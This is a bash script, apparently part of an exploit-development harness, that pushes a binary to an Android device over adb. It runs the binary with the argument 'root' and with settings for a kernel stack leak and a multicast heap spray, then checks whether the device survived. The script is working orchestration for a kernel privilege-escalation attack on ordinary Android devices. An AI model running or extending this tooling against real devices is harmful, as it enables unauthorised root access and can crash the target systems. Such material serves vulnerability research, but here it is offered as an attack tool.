#!/bin/bash
# 阶段1（不触发链）：只验证 stack 泄漏是否可靠 + MCAST 喷涂是否落地。设备应存活，可反复跑。
ADB="adb -s 192.168.31.142:5555"; BIN=${BIN:-/data/deepseek_harness_projects/dsh-go-repos/tmp/root/bin/glf.p23}
ENVS="G12_TEXT_BASE=0xffffff8008080000 G12_LEAK_VERIFY=1 G12_W_TIMEOUT_MS=2000 G12_W_TIMEOUT_ABS=1 G12_RQ_DELAY_MS=50 G12_CLEAN1=1 G12_PARK_FOREVER=1 G12_DUMP_BUF=1 G12_MCAST_OPT=48 G12_NO_EXIT=1 G12_FX2_UID=1 G12_PARK_SPIN=1 G12_SKIP_SLIDE=1 G12_MARK_SD=1"
wait_up(){ for i in $(seq 1 60); do timeout 8 $ADB connect 192.168.31.142:5555 >/dev/null 2>&1
  U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); [ -n "$U" ] && { echo "$U"; return 0; }; sleep 10; done; return 1; }
U0=$(wait_up) || { echo "no device"; exit 0; }
timeout 30 $ADB shell 'rm -f /sdcard/gl_marks.txt' >/dev/null 2>&1
timeout 90 $ADB push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
echo "md5=$(timeout 20 $ADB shell 'md5sum /data/local/tmp/glfZ'|cut -d' ' -f1|tr -d '\r')"
timeout 120 $ADB shell "cd /data/local/tmp && $ENVS timeout 70 ./glfZ root" 2>&1|grep -aE "stack leak|stack-confirmed|stamp" | head -4
U1=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
U=$(timeout 12 $ADB shell 'cat /data/local/tmp/fx2_uid.txt 2>/dev/null|tr -d "\r"' 2>/dev/null)
M=$(timeout 12 $ADB shell 'cat /sdcard/gl_marks.txt 2>/dev/null' 2>/dev/null|tr -d '\r'|tr '\n' '|')
V="CRASH"; [ -n "$U1" ] && [ "$U1" -gt "$U0" ] 2>/dev/null && V="ALIVE"
echo "[stage1] $V  U0=$U0 U1=$U1"
echo "  marks: ${M:0:260}"
